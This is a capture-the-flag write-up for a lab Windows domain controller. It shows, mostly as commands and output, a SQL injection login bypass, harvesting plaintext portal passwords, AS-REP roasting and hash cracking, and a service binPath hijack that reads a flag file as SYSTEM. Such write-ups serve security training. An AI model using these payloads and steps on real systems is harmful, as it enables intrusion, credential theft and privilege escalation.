![cover](images/regalia/cover.jpg)

## Overview

REGALIA is a medium Windows domain controller running a PHP staff portal on IIS. The chain is a SQL injection in the login form, plaintext service passwords in the portal database, an AS-REP roastable account on the competition build, and a Windows service hijack for SYSTEM. 50 points, both flags.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.112.28
PORT     STATE SERVICE
53/tcp   open  domain
80/tcp   open  http
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
5985/tcp open  wsman
9389/tcp open  adws
$ nxc smb 10.10.112.28
SMB 10.10.112.28 445 DC01 [*] Windows Server 2022 Build 20348 (name:DC01) (domain:regalia.ulfr) (signing:True)
$ curl -s http://regalia.ulfr/ | grep -o "<title>[^<]*"
<title>Royal Lands Registry</title>
```

A Windows DC with a PHP staff portal on IIS, the Royal Lands Registry.

## Foothold: the login injection

login.php builds its query by string concatenation, a comment in the source calls it the legacy SSO bridge query. A quote in the username with a comment terminator bypasses the password check entirely:

```bash
$ curl -s -X POST http://regalia.ulfr/login.php --data "username=s.hamilton'--&password=x" -i | head -1
HTTP/1.1 302 Found
Location: dashboard.php
```

![the staff portal login with the SQLi payload](images/regalia/login_filled.png)

Authenticated as the portal administrator. The dashboard renders the staff table, and the underlying database stores staff passwords in plain text. The portal seed file carries the comment that the password column syncs nightly from AD by the SSO bridge, which makes the staff table a live password store:

```bash
s.hamilton   Portal Administrator   <60 char token>
e.finch      Registry Clerk         F1nch@Regal2024!
r.valentine  Registrar              V@lent1neRegal
j.pope       Archives Officer       P0pe!Archive24
```

![the staff dashboard behind the SQLi bypass](images/regalia/dashboard_bypassed.png)

## Foothold as e.finch and the user flag

e.finch is a member of Remote Management Users, so that password goes straight to WinRM:

```bash
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!'
WINRM 10.10.112.28 5985 DC01 [+] regalia.ulfr\e.finch:F1nch@Regal2024! (Pwn3d!)
$ nxc winrm 10.10.112.28 -u e.finch -p 'F1nch@Regal2024!' -X 'type C:\Users\e.finch\Desktop\user.txt'
nestcon{user_cb94060a7d6b74ec}
```

User flag down. As e.finch everything local is locked down hard, no SCM rights, no tasks, no impersonate. The one writable corner is C:\RoyalRegistry and its RegistryBackup$ SMB share.

## Enumeration: the service account, two ways

The account that matters is svc_registrar. During the competition run it had kerberos preauth disabled, so we roasted it and cracked the hash with rockyou plus the dive rule:

```bash
$ impacket-GetNPUsers regalia.ulfr/svc_registrar -no-pass -dc-ip 10.10.112.28
$krb5asrep$23$svc_registrar@REGALIA.ULFR:...
$ hashcat -m 18200 asrep.hash rockyou.txt -r dive.rule
Registr@r2024
```

On the replay build the preauth flag is gone and that crack is dead, but the box hands you the password anyway: svc_registrar reuses j.pope's portal password:

```bash
$ nxc smb 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24'
SMB 10.10.112.28 445 DC01 [+] regalia.ulfr\svc_registrar:P0pe!Archive24
```

Same account, same lane, one less crack. It is also a Remote Management Users member, so the password goes straight into WinRM.

## Privilege escalation: SYSTEM by hijacking RoyalSyncSvc

svc_registrar can not do much on the box either, except one thing that matters. It has change configuration rights on the RoyalSyncSvc service. That service runs as SYSTEM, and its binary path can be rewritten by a service account with those rights:

```bash
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X 'sc.exe qc RoyalSyncSvc'
SERVICE_NAME: RoyalSyncSvc
START_TYPE   : 3  DEMAND_START
BINARY_PATH_NAME : C:\Windows\System32\timeout.exe /t 86400 /nobreak
SERVICE_START_NAME : LocalSystem
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X \
  'sc.exe config RoyalSyncSvc binPath= "cmd.exe /c copy /Y C:\Users\Administrator\Desktop\root.txt C:\RoyalRegistry\backup\rootflag.txt"'
[SC] ChangeServiceConfig SUCCESS
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X 'sc.exe start RoyalSyncSvc'
[SC] StartService FAILED 1053:
```

The 1053 is cosmetic: cmd exits without a service dispatcher, the copy already ran as SYSTEM. The RegistryBackup$ share carries the loot out, and the direct read stays blocked by an explicit deny ACE for e.finch on root.txt:

```bash
$ smbclient //10.10.112.28/RegistryBackup$ -U 'REGALIA\e.finch%F1nch@Regal2024!' -c 'get rootflag.txt'
nestcon{root_a3aadabdbeb29d1f}
$ nxc winrm 10.10.112.28 -u svc_registrar -p 'P0pe!Archive24' -X \
  'sc.exe config RoyalSyncSvc binPath= "C:\Windows\System32\timeout.exe /t 86400 /nobreak"'
[SC] ChangeServiceConfig SUCCESS
```

![the service hijack and the SYSTEM copy of the root flag](images/regalia/t3_root.png)

## Flags and the traps

```bash
user  nestcon{user_cb94060a7d6b74ec}
root  nestcon{root_a3aadabdbeb29d1f}
```

Two traps on this box are worth writing down. The nightly crown archive sync story hands you svc_crown credentials that do authenticate against the domain, but the sync job itself never runs, waiting for it is wasted time. And the flag injection script in C:\Ulfr resets e.finch's password, restores the service binary path after a hijack, and scrubs shadow credential keys on every spawn, so clean up after yourself if you want the box to behave on the next run.
